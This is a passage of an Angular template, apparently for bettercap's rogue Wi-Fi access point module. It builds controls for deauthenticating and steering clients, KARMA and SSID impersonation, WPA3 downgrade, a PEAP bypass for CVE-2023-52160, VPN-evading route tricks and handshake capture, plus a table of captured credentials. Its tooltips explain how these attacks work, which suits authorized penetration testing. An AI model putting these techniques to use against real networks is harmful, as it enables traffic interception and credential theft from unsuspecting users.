'ssids'\" (click)=\"liveTab = 'ssids'\">\n          <i class=\"fas fa-wifi\"></i> SSIDs\n          <span class=\"badge badge-pill badge-secondary\">{{ snapshot.ssids.length }}</span>\n        </a>\n      </li>\n      <li class=\"nav-item\">\n        <a href=\"javascript:void(0)\" class=\"nav-link\" [class.active]=\"liveTab == 'events'\" (click)=\"liveTab = 'events'\">\n          <i class=\"fas fa-stream\"></i> Events\n          <span class=\"badge badge-pill badge-secondary\">{{ rogueEvents.length }}</span>\n        </a>\n      </li>\n      <li class=\"nav-item\">\n        <a href=\"javascript:void(0)\" class=\"nav-link\" [class.active]=\"liveTab == 'config'\" (click)=\"openConfig()\">\n          <i class=\"fas fa-cog\"></i> Configuration\n        </a>\n      </li>\n    </ul>\n\n    <div class=\"rogue-tab-content\">\n\n      <div *ngIf=\"liveTab == 'clients'\">\n        <div class=\"table-responsive\">\n          <table class=\"table table-sm table-dark rogue-table\">\n            <thead>\n              <tr>\n                <th>Client</th>\n                <th>Vendor</th>\n                <th>SSID</th>\n                <th>IP</th>\n                <th>AID</th>\n                <th>Family</th>\n                <th>State</th>\n                <th>RX / TX</th>\n                <th>Last Seen</th>\n                <th width=\"1%\">Actions</th>\n              </tr>\n            </thead>\n            <tbody>\n              <tr *ngIf=\"snapshot.clients.length == 0\">\n                <td colspan=\"10\" class=\"text-center text-muted\"><i>No clients associated yet.</i></td>\n              </tr>\n              <tr *ngFor=\"let client of snapshot.clients\">\n                <td class=\"nowrap\">\n                  <button type=\"button\" class=\"btn btn-sm btn-link rogue-copy\" (click)=\"copy(client.mac, 'MAC')\" ngbTooltip=\"Copy MAC\">\n                    {{ client.mac | uppercase }}\n                  </button>\n                  <span *ngIf=\"aliasFor(client.mac)\" class=\"badge badge-secondary\">{{ aliasFor(client.mac) }}</span>\n                </td>\n                <td>\n                  <span *ngIf=\"client.vendor\">{{ client.vendor }}</span>\n                  <span *ngIf=\"!client.vendor\" class=\"text-muted\">unknown</span>\n                </td>\n                <td>{{ client.ssid || '-' }}</td>\n                <td class=\"nowrap\">{{ client.ip || '-' }}</td>\n                <td class=\"nowrap\">{{ client.aid }}</td>\n                <td>{{ client.family || '-' }}</td>\n                <td>\n                  <span *ngIf=\"client.asleep\" class=\"badge badge-warning\">sleeping</span>\n                  <span *ngIf=\"!client.asleep\" class=\"badge badge-success\">awake</span>\n                </td>\n                <td class=\"nowrap\">{{ client.rx_bytes | size }} / {{ client.tx_bytes | size }}</td>\n                <td class=\"nowrap\">{{ timeLabel(client.last_seen) }}</td>\n                <td class=\"nowrap\">\n                  <button type=\"button\" class=\"btn btn-sm btn-outline-warning btn-action\" (click)=\"deauth(client)\" ngbTooltip=\"Deauthenticate client\">\n                    <i class=\"fas fa-bolt\"></i> Deauth\n                  </button>\n                  <button type=\"button\" class=\"btn btn-sm btn-outline-info btn-action\" (click)=\"btm(client)\" ngbTooltip=\"BTM (BSS Transition Management) is an 802.11v request that suggests the client roam to the rogue AP, spoofed as its current AP. Supported clients (Android, wpa_supplicant) may move to us; sticky clients may still need Deauth first.\">\n                    <i class=\"fas fa-route\"></i> BTM\n                  </button>\n                </td>\n              </tr>\n            </tbody>\n          </table>\n        </div>\n      </div>\n\n      <div *ngIf=\"liveTab == 'findings'\">\n        <ng-container *ngTemplateOutlet=\"findingsBlock\"></ng-container>\n      </div>\n\n      <div *ngIf=\"liveTab == 'ssids'\">\n        <div class=\"table-responsive\">\n          <table class=\"table table-sm table-dark rogue-table\">\n            <thead>\n              <tr>\n                <th>SSID</th>\n                <th>Encryption</th>\n                <th>Source</th>\n                <th>Hot</th>\n                <th>Clients</th>\n              </tr>\n            </thead>\n            <tbody>\n              <tr *ngIf=\"snapshot.ssids.length == 0\">\n                <td colspan=\"5\" class=\"text-center text-muted\"><i>No SSIDs advertised yet.</i></td>\n              </tr>\n              <tr *ngFor=\"let s of snapshot.ssids\">\n                <td>\n                  <strong *ngIf=\"s.ssid\">{{ s.ssid }}</strong>\n                  <span *ngIf=\"!s.ssid\" class=\"text-muted\">(empty SSID)</span>\n                </td>\n                <td>{{ s.encryption }}</td>\n                <td><span class=\"badge badge-secondary\">{{ s.source }}</span></td>\n                <td>\n                  <span *ngIf=\"s.hot\" class=\"badge badge-warning\">hot</span>\n                  <span *ngIf=\"!s.hot\" class=\"text-muted\">-</span>\n                </td>\n                <td>{{ s.clients }}</td>\n              </tr>\n            </tbody>\n          </table>\n        </div>\n      </div>\n\n      <div *ngIf=\"liveTab == 'events'\">\n        <div class=\"table-responsive\">\n          <table class=\"table table-sm table-dark rogue-table\">\n            <thead>\n              <tr>\n                <th width=\"1%\">Time</th>\n                <th width=\"1%\">Type</th>\n                <th>Event</th>\n              </tr>\n            </thead>\n            <tbody>\n              <tr *ngIf=\"rogueEvents.length == 0\">\n                <td colspan=\"3\" class=\"text-center text-muted\"><i>No rogue AP events yet.</i></td>\n              </tr>\n              <tr *ngFor=\"let ev of rogueEvents\">\n                <td class=\"nowrap\">{{ ev.time | date: 'HH:mm:ss' }}</td>\n                <td class=\"nowrap\"><span class=\"badge badge-dark\">{{ ev.tag }}</span></td>\n                <td><event-data [event]=\"ev\"></event-data></td>\n              </tr>\n            </tbody>\n          </table>\n        </div>\n      </div>\n\n      <div *ngIf=\"liveTab == 'config'\">\n        <div class=\"rogue-running-config-note d-flex justify-content-between align-items-center\">\n          <span>\n            <i class=\"fas fa-info-circle\"></i>\n            Changing parameters while running requires restarting the rogue AP. Use <strong>Apply &amp; Restart</strong> below.\n          </span>\n          <button type=\"button\" class=\"btn btn-sm btn-outline-light\" (click)=\"closeConfig()\">\n            <i class=\"fas fa-times\"></i> Back to live view\n          </button>\n        </div>\n        <ng-container *ngTemplateOutlet=\"configBlock\"></ng-container>\n      </div>\n\n    </div>\n  </ng-container>\n\n  <!-- CONFIGURATION TEMPLATE -->\n  <ng-template #configBlock>\n    <div *ngIf=\"!snapshot.supported\" class=\"alert alert-warning rogue-alert\">\n      <i class=\"fas fa-exclamation-triangle\"></i>\n      <strong>wifi.rogue is only supported on Linux.</strong>\n      The configuration is shown for reference, but the rogue AP can not be started on this platform.\n    </div>\n\n    <div class=\"rogue-presets\" *ngIf=\"!snapshot.running\">\n      <button *ngFor=\"let p of presets\" type=\"button\" class=\"preset-card\" (click)=\"applyPreset(p)\"\n        [disabled]=\"!snapshot.supported || starting\">\n        <strong>{{ p.name }}</strong>\n        <small>{{ p.description }}</small>\n      </button>\n    </div>\n\n    <div class=\"rogue-section\">\n      <h5><i class=\"fas fa-wifi\"></i> Radio &amp; Identity</h5>\n      <div class=\"row\">\n        <div class=\"col-md-4\">\n          <label>Wireless interface</label>\n          <input list=\"rogue-iface-list\" class=\"form-control form-control-sm param-input\" name=\"rogue-interface\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.interface']\"\n            (ngModelChange)=\"updateField('wifi.interface', $event)\" [placeholder]=\"interfacePlaceholder()\">\n          <datalist id=\"rogue-iface-list\">\n            <option *ngFor=\"let name of ifaceNames\" [value]=\"name\"></option>\n          </datalist>\n          <small class=\"form-text text-muted\">Leave empty for the session interface, or use a USB radio selection (usb0 / usb:VID:PID).</small>\n        </div>\n        <div class=\"col-md-4\">\n          <label>Base SSID</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-ssid\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.ssid']\"\n            (ngModelChange)=\"updateField('wifi.rogue.ssid', $event)\" placeholder=\"FreeWiFi\">\n          <small class=\"form-text text-muted\">May be empty: only KARMA/pool/learned SSIDs are then served.</small>\n        </div>\n        <div class=\"col-md-4\">\n          <label>Encryption / security</label>\n          <select class=\"form-control form-control-sm param-input\" name=\"rogue-encryption\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.encryption']\"\n            (ngModelChange)=\"updateField('wifi.rogue.encryption', $event)\">\n            <option value=\"open\">open</option>\n            <option value=\"wpa2\">wpa2</option>\n            <option value=\"wpa3\">wpa3 (transition)</option>\n            <option value=\"wpa3-only\">wpa3-only</option>\n            <option value=\"enterprise\">enterprise</option>\n            <option value=\"owe\">owe</option>\n          </select>\n        </div>\n      </div>\n      <div class=\"row mt-2\">\n        <div class=\"col-md-3\">\n          <label>BSSID</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-bssid\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.bssid']\"\n            (ngModelChange)=\"updateField('wifi.rogue.bssid', $event)\" placeholder=\"auto (interface MAC)\">\n        </div>\n        <div class=\"col-md-3\">\n          <label>Channel</label>\n          <input type=\"number\" min=\"0\" max=\"233\" class=\"form-control form-control-sm param-input\" name=\"rogue-channel\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.channel']\"\n            (ngModelChange)=\"updateField('wifi.rogue.channel', $event)\">\n          <small class=\"form-text text-muted\">0 = keep current channel.</small>\n        </div>\n        <div class=\"col-md-3\" *ngIf=\"showPasswordField()\">\n          <label>WPA password (optional)</label>\n          <input type=\"password\" class=\"form-control form-control-sm param-input\" name=\"rogue-password\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.password']\"\n            (ngModelChange)=\"updateField('wifi.rogue.password', $event)\">\n          <small class=\"form-text text-muted\" *ngIf=\"encryption() == 'wpa2'\">Empty captures half handshakes; set for a working WPA2 AP.</small>\n        </div>\n        <div class=\"col-md-3\" *ngIf=\"showWpa3Fields()\">\n          <label>WPA3 SAE wordlist</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-wpa3-wordlist\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.wpa3.wordlist']\"\n            (ngModelChange)=\"updateField('wifi.rogue.wpa3.wordlist', $event)\" placeholder=\"/path/to/wordlist.txt\">\n        </div>\n      </div>\n      <div class=\"row mt-2\" *ngIf=\"showWpa3Fields()\">\n        <div class=\"col-md-12\">\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-wpa3-tdi\"\n              [checked]=\"isTrue(cfg['wifi.rogue.wpa3.tdi'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.wpa3.tdi', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-wpa3-tdi\">Transition Disable KDE (wifi.rogue.wpa3.tdi)</label>\n          </div>\n        </div>\n      </div>\n      <div class=\"row mt-2\" *ngIf=\"showOweField()\">\n        <div class=\"col-md-12\">\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-owe-transition\"\n              [checked]=\"isTrue(cfg['wifi.rogue.owe_transition'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.owe_transition', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-owe-transition\">Advertise OWE companion on open base SSID (wifi.rogue.owe_transition)\n              <small class=\"form-text text-muted font-weight-normal\">OWE (Opportunistic Wireless Encryption) is Enhanced Open: encrypted Wi-Fi without a password. Clients that support OWE can join this encrypted companion network automatically while the rogue AP still holds the keys and can read the traffic.</small>\n            </label>\n          </div>\n        </div>\n      </div>\n    </div>\n\n    <div class=\"rogue-section\" *ngIf=\"showEnterpriseFields()\">\n      <h5><i class=\"fas fa-building\"></i> Enterprise / PEAP</h5>\n      <div class=\"row\">\n        <div class=\"col-md-4\">\n          <label>PEAP certificate (PEM path)</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-ent-cert\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.enterprise.cert']\"\n            (ngModelChange)=\"updateField('wifi.rogue.enterprise.cert', $event)\" placeholder=\"optional, auto-generated if empty\">\n        </div>\n        <div class=\"col-md-4\">\n          <label>PEAP private key (PEM path)</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-ent-key\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.enterprise.key']\"\n            (ngModelChange)=\"updateField('wifi.rogue.enterprise.key', $event)\" placeholder=\"optional\">\n        </div>\n        <div class=\"col-md-4\">\n          <label>Certificate CN</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-ent-cn\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.enterprise.cn']\"\n            (ngModelChange)=\"updateField('wifi.rogue.enterprise.cn', $event)\" placeholder=\"e.g. radius.example.com\">\n        </div>\n      </div>\n      <div class=\"row mt-2\">\n        <div class=\"col-md-6\">\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-ent-bypass\"\n              [checked]=\"isTrue(cfg['wifi.rogue.enterprise.tlv_bypass'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.enterprise.tlv_bypass', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-ent-bypass\">PEAP TLV bypass, CVE-2023-52160 (wifi.rogue.enterprise.tlv_bypass)</label>\n          </div>\n        </div>\n        <div class=\"col-md-6\">\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-passpoint\"\n              [checked]=\"isTrue(cfg['wifi.rogue.passpoint'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.passpoint', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-passpoint\">Advertise Passpoint / Hotspot 2.0 (wifi.rogue.passpoint)</label>\n          </div>\n        </div>\n      </div>\n      <div class=\"row mt-2\" *ngIf=\"showPasspointFields()\">\n        <div class=\"col-md-3\">\n          <label>Roaming consortium OIs (hex)</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-pp-ois\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.passpoint.ois']\"\n            (ngModelChange)=\"updateField('wifi.rogue.passpoint.ois', $event)\">\n        </div>\n        <div class=\"col-md-3\">\n          <label>NAI realms</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-pp-realms\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.passpoint.realms']\"\n            (ngModelChange)=\"updateField('wifi.rogue.passpoint.realms', $event)\" placeholder=\"eduroam.org\">\n        </div>\n        <div class=\"col-md-3\">\n          <label>Domains</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-pp-domains\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.passpoint.domains']\"\n            (ngModelChange)=\"updateField('wifi.rogue.passpoint.domains', $event)\">\n        </div>\n        <div class=\"col-md-3\">\n          <label>MCC + MNC</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-pp-mccmnc\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.passpoint.mccmnc']\"\n            (ngModelChange)=\"updateField('wifi.rogue.passpoint.mccmnc', $event)\" placeholder=\"e.g. 00101\">\n        </div>\n      </div>\n    </div>\n\n    <div class=\"rogue-section\">\n      <h5><i class=\"fas fa-bullseye\"></i> Attraction &amp; Impersonation</h5>\n      <div class=\"row\">\n        <div class=\"col-md-12 rogue-checks\">\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-karma\"\n              [checked]=\"isTrue(cfg['wifi.rogue.karma'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.karma', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-karma\">KARMA probes</label>\n          </div>\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-loud\"\n              [checked]=\"isTrue(cfg['wifi.rogue.loud'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.loud', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-loud\">Loud mode</label>\n          </div>\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-hidden\"\n              [checked]=\"isTrue(cfg['wifi.rogue.hidden'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.hidden', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-hidden\">Hidden SSID probe bait</label>\n          </div>\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-modern-phy\"\n              [checked]=\"isTrue(cfg['wifi.rogue.modern_phy'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.modern_phy', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-modern-phy\">Clone modern PHY capabilities</label>\n          </div>\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-essid-strip\"\n              [checked]=\"isTrue(cfg['wifi.rogue.essid_strip'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.essid_strip', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-essid-strip\">ESSID strip (carriage return)</label>\n          </div>\n        </div>\n      </div>\n      <div class=\"row mt-2\">\n        <div class=\"col-md-6\">\n          <label>Impersonation pool (comma separated SSIDs)</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-pool\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.pool']\"\n            (ngModelChange)=\"updateField('wifi.rogue.pool', $event)\">\n        </div>\n        <div class=\"col-md-6\">\n          <label>Pool credentials (ssid:password, comma separated)</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-pool-creds\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.pool.creds']\"\n            (ngModelChange)=\"updateField('wifi.rogue.pool.creds', $event)\">\n        </div>\n      </div>\n      <div class=\"row mt-2\">\n        <div class=\"col-md-5\">\n          <label>Filter SSIDs (comma separated)</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-filter-ssid\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.filter.ssid']\"\n            (ngModelChange)=\"updateField('wifi.rogue.filter.ssid', $event)\">\n        </div>\n        <div class=\"col-md-2\">\n          <label>SSID filter mode</label>\n          <select class=\"form-control form-control-sm param-input\" name=\"rogue-filter-ssid-mode\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.filter.ssid.mode']\"\n            (ngModelChange)=\"updateField('wifi.rogue.filter.ssid.mode', $event)\">\n            <option value=\"allow\">allow</option>\n            <option value=\"deny\">deny</option>\n          </select>\n        </div>\n        <div class=\"col-md-3\">\n          <label>Filter client MACs</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-filter-mac\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.filter.mac']\"\n            (ngModelChange)=\"updateField('wifi.rogue.filter.mac', $event)\">\n        </div>\n        <div class=\"col-md-2\">\n          <label>MAC filter mode</label>\n          <select class=\"form-control form-control-sm param-input\" name=\"rogue-filter-mac-mode\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.filter.mac.mode']\"\n            (ngModelChange)=\"updateField('wifi.rogue.filter.mac.mode', $event)\">\n            <option value=\"allow\">allow</option>\n            <option value=\"deny\">deny</option>\n          </select>\n        </div>\n      </div>\n    </div>\n\n    <div class=\"rogue-section\">\n      <h5><i class=\"fas fa-network-wired\"></i> Network / DHCP / Captive Portal</h5>\n      <div class=\"row\">\n        <div class=\"col-md-12 rogue-checks\">\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-dhcp\"\n              [checked]=\"isTrue(cfg['wifi.rogue.dhcp'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.dhcp', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-dhcp\">Built-in DHCP server</label>\n          </div>\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-forward\"\n              [checked]=\"isTrue(cfg['wifi.rogue.forward'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.forward', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-forward\">Forward / NAT clients to the Internet</label>\n          </div>\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-route-overlap\"\n              [checked]=\"isTrue(cfg['wifi.rogue.route_overlap'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.route_overlap', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-route-overlap\">Route overlap trick (0.0.0.0/1 + 128.0.0.0/1)\n              <small class=\"form-text text-muted font-weight-normal\">Advertises two half-internet routes via DHCP. Because they are more specific than a normal 0.0.0.0/0 default route, clients may prefer the rogue AP over their existing gateway or VPN.</small>\n            </label>\n          </div>\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-forward-mcast\"\n              [checked]=\"isTrue(cfg['wifi.rogue.forward_mcast'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.forward_mcast', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-forward-mcast\">Forward host broadcast/multicast</label>\n          </div>\n        </div>\n      </div>\n      <div class=\"row mt-2\">\n        <div class=\"col-md-3\">\n          <label>DHCP subnet</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-subnet\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.subnet']\"\n            (ngModelChange)=\"updateField('wifi.rogue.subnet', $event)\">\n        </div>\n        <div class=\"col-md-3\">\n          <label>Upstream interface</label>\n          <input list=\"rogue-upstream-list\" class=\"form-control form-control-sm param-input\" name=\"rogue-upstream\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.upstream']\"\n            (ngModelChange)=\"updateField('wifi.rogue.upstream', $event)\" placeholder=\"any routed interface\">\n          <datalist id=\"rogue-upstream-list\">\n            <option *ngFor=\"let name of ifaceNames\" [value]=\"name\"></option>\n          </datalist>\n        </div>\n        <div class=\"col-md-3\">\n          <label>Extra DHCP routes (CIDRs, comma separated)</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-dhcp-routes\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.dhcp.routes']\"\n            (ngModelChange)=\"updateField('wifi.rogue.dhcp.routes', $event)\">\n        </div>\n        <div class=\"col-md-3\">\n          <label>Captive portal directory</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-captive-portal\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.captive_portal']\"\n            (ngModelChange)=\"updateField('wifi.rogue.captive_portal', $event)\" placeholder=\"empty = disabled\">\n          <small class=\"form-text text-muted\">Requires DHCP; must be an existing directory on the bettercap host.</small>\n        </div>\n      </div>\n    </div>\n\n    <div class=\"rogue-section\">\n      <h5><i class=\"fas fa-crosshairs\"></i> Capture &amp; Steering</h5>\n      <div class=\"row\">\n        <div class=\"col-md-12 rogue-checks\">\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-soft-deauth\"\n              [checked]=\"isTrue(cfg['wifi.rogue.soft_deauth'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.soft_deauth', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-soft-deauth\">Soft deauth after M2 capture\n              <small class=\"form-text text-muted font-weight-normal\">After capturing WPA2 handshake message 2 (M2), send a reason-5 AP busy deauth. Clients retry instead of treating it as a wrong password, producing fresh handshake attempts.</small>\n            </label>\n          </div>\n          <div class=\"form-check form-check-inline\">\n            <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-autosteer\"\n              [checked]=\"isTrue(cfg['wifi.rogue.autosteer'])\"\n              (change)=\"setBoolFromEvent('wifi.rogue.autosteer', $event)\">\n            <label class=\"form-check-label\" for=\"rogue-autosteer\">Autosteer clients from real APs</label>\n          </div>\n        </div>\n      </div>\n      <div class=\"row mt-2\">\n        <div class=\"col-md-3\">\n          <label>Handshake output file</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-handshakes-file\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.handshakes.file']\"\n            (ngModelChange)=\"updateField('wifi.handshakes.file', $event)\">\n        </div>\n        <div class=\"col-md-2\">\n          <label>Deauth reason</label>\n          <input type=\"number\" class=\"form-control form-control-sm param-input\" name=\"rogue-deauth-reason\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.deauth.reason']\"\n            (ngModelChange)=\"updateField('wifi.rogue.deauth.reason', $event)\">\n        </div>\n        <div class=\"col-md-2\">\n          <label>Ack shadow mode</label>\n          <select class=\"form-control form-control-sm param-input\" name=\"rogue-ack-shadow\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.ack_shadow']\"\n            (ngModelChange)=\"updateField('wifi.rogue.ack_shadow', $event)\">\n            <option value=\"ibss\">ibss</option>\n            <option value=\"ap\">ap</option>\n            <option value=\"none\">none</option>\n          </select>\n        </div>\n        <div class=\"col-md-2\">\n          <label>Shadow SSID</label>\n          <input class=\"form-control form-control-sm param-input\" name=\"rogue-shadow-ssid\"\n            [ngModelOptions]=\"{standalone: true}\" [ngModel]=\"cfg['wifi.rogue.shadow_ssid']\"\n            (ngModelChange)=\"updateField('wifi.rogue.shadow_ssid', $event)\">\n        </div>\n      </div>\n    </div>\n\n    <div class=\"rogue-preflight\">\n      <h5><i class=\"fas fa-clipboard-check\"></i> Preflight</h5>\n      <div class=\"form-check mb-2\">\n        <input class=\"form-check-input\" type=\"checkbox\" id=\"rogue-stop-competing\"\n          [checked]=\"stopCompeting\" (change)=\"setStopCompetingFromEvent($event)\">\n        <label class=\"form-check-label\" for=\"rogue-stop-competing\">\n          Stop wifi.recon / wifi.bruteforce automatically before starting\n        </label>\n      </div>\n      <div *ngFor=\"let c of checks\" class=\"preflight-row\" [ngClass]=\"'preflight-' + c.level\">\n        <i class=\"fas\" [ngClass]=\"{'fa-check-circle': c.ok && c.level == 'ok', 'fa-exclamation-triangle': c.level == 'warn', 'fa-times-circle': !c.ok}\"></i>\n        <span class=\"preflight-label\">{{ c.label }}</span>\n        <span class=\"preflight-detail\" *ngIf=\"c.detail\">— {{ c.detail }}</span>\n      </div>\n    </div>\n\n    <div *ngIf=\"validationErrors.length > 0\" class=\"alert alert-danger rogue-validation\">\n      <strong><i class=\"fas fa-times-circle\"></i> Validation errors</strong>\n      <ul class=\"mb-0 mt-1\">\n        <li *ngFor=\"let e of validationErrors\">{{ e }}</li>\n      </ul>\n    </div>\n\n    <div *ngIf=\"showPreview\" class=\"rogue-preview\">\n      <div class=\"d-flex justify-content-between align-items-center mb-1\">\n        <strong><i class=\"fas fa-code\"></i> Command preview</strong>\n        <button type=\"button\" class=\"btn btn-sm btn-outline-secondary\" (click)=\"copy(commandPreview, 'command preview')\">\n          <i class=\"fas fa-copy\"></i> Copy\n        </button>\n      </div>\n      <pre>{{ commandPreview }}</pre>\n    </div>\n\n    <div class=\"rogue-actions\">\n      <button type=\"button\" class=\"btn btn-sm btn-danger\" (click)=\"start(snapshot.running)\"\n        [disabled]=\"!snapshot.supported || starting || validationErrors.length > 0\">\n        <i class=\"fas\" [ngClass]=\"starting ? 'fa-spinner fa-spin' : 'fa-broadcast-tower'\"></i>\n        {{ starting ? 'Applying...' : (snapshot.running ? 'Apply & Restart' : 'Start Rogue AP') }}\n      </button>\n      <button type=\"button\" class=\"btn btn-sm btn-outline-secondary\" (click)=\"reloadFromEnv()\" [disabled]=\"starting\">\n        <i class=\"fas fa-undo\"></i> Reload current parameters\n      </button>\n      <button type=\"button\" class=\"btn btn-sm btn-outline-secondary\" (click)=\"showPreview = !showPreview\">\n        <i class=\"fas fa-code\"></i> {{ showPreview ? 'Hide' : 'Show' }} command preview\n      </button>\n      <button *ngIf=\"snapshot.running\" type=\"button\" class=\"btn btn-sm btn-outline-light\" (click)=\"closeConfig()\"\n        [disabled]=\"starting\">\n        <i class=\"fas fa-times\"></i> Close configuration\n      </button>\n    </div>\n  </ng-template>\n\n  <!-- FINDINGS TEMPLATE -->\n  <ng-template #findingsBlock>\n    <div *ngIf=\"!hasFindings()\" class=\"rogue-empty-findings\">\n      <i class=\"fas fa-inbox\"></i> No findings captured yet.\n    </div>\n\n    <div class=\"rogue-finding-card\" *ngIf=\"snapshot.findings.credentials.length > 0\">\n      <h5><i class=\"fas fa-user-secret\"></i> Enterprise credentials <span class=\"badge badge-danger\">{{ snapshot.findings.credentials.length }}</span></h5>\n      <div class=\"table-responsive\">\n        <table class=\"table table-sm table-dark rogue-table\">\n          <thead>\n            <tr>\n              <th>Client</th>\n              <th>SSID</th>\n              <th>Username</th>\n              <th>Password</th>\n              <th>Hash</th>\n            </tr>\n          </thead>\n          <tbody>\n            <tr *ngFor=\"let c of snapshot.findings.credentials; let i = index\">\n              <td class=\"nowrap mono\">{{ c.client }}</td>\n              <td>{{ c.ssid || '-' }}</td>\n              <td class=\"nowrap\">\n                <span>{{ c.username || '-' }}</span>\n                <button *ngIf=\"c.username\" type=\"button\" class=\"btn btn-sm btn-link rogue-secret-btn\" (click)=\"copy(c.username, 'username')\" ngbTooltip=\"Copy username\">\n                  <i class=\"fas fa-copy\"></i>\n                </button>\n              </td>\n              <td class=\"nowrap\">\n                <span class=\"mono\">{{ secretDisplay(c.password, secretKey('cred', i, 'password')) }}</span>\n                <button *ngIf=\"c.password\" type=\"button\" class=\"btn btn-sm 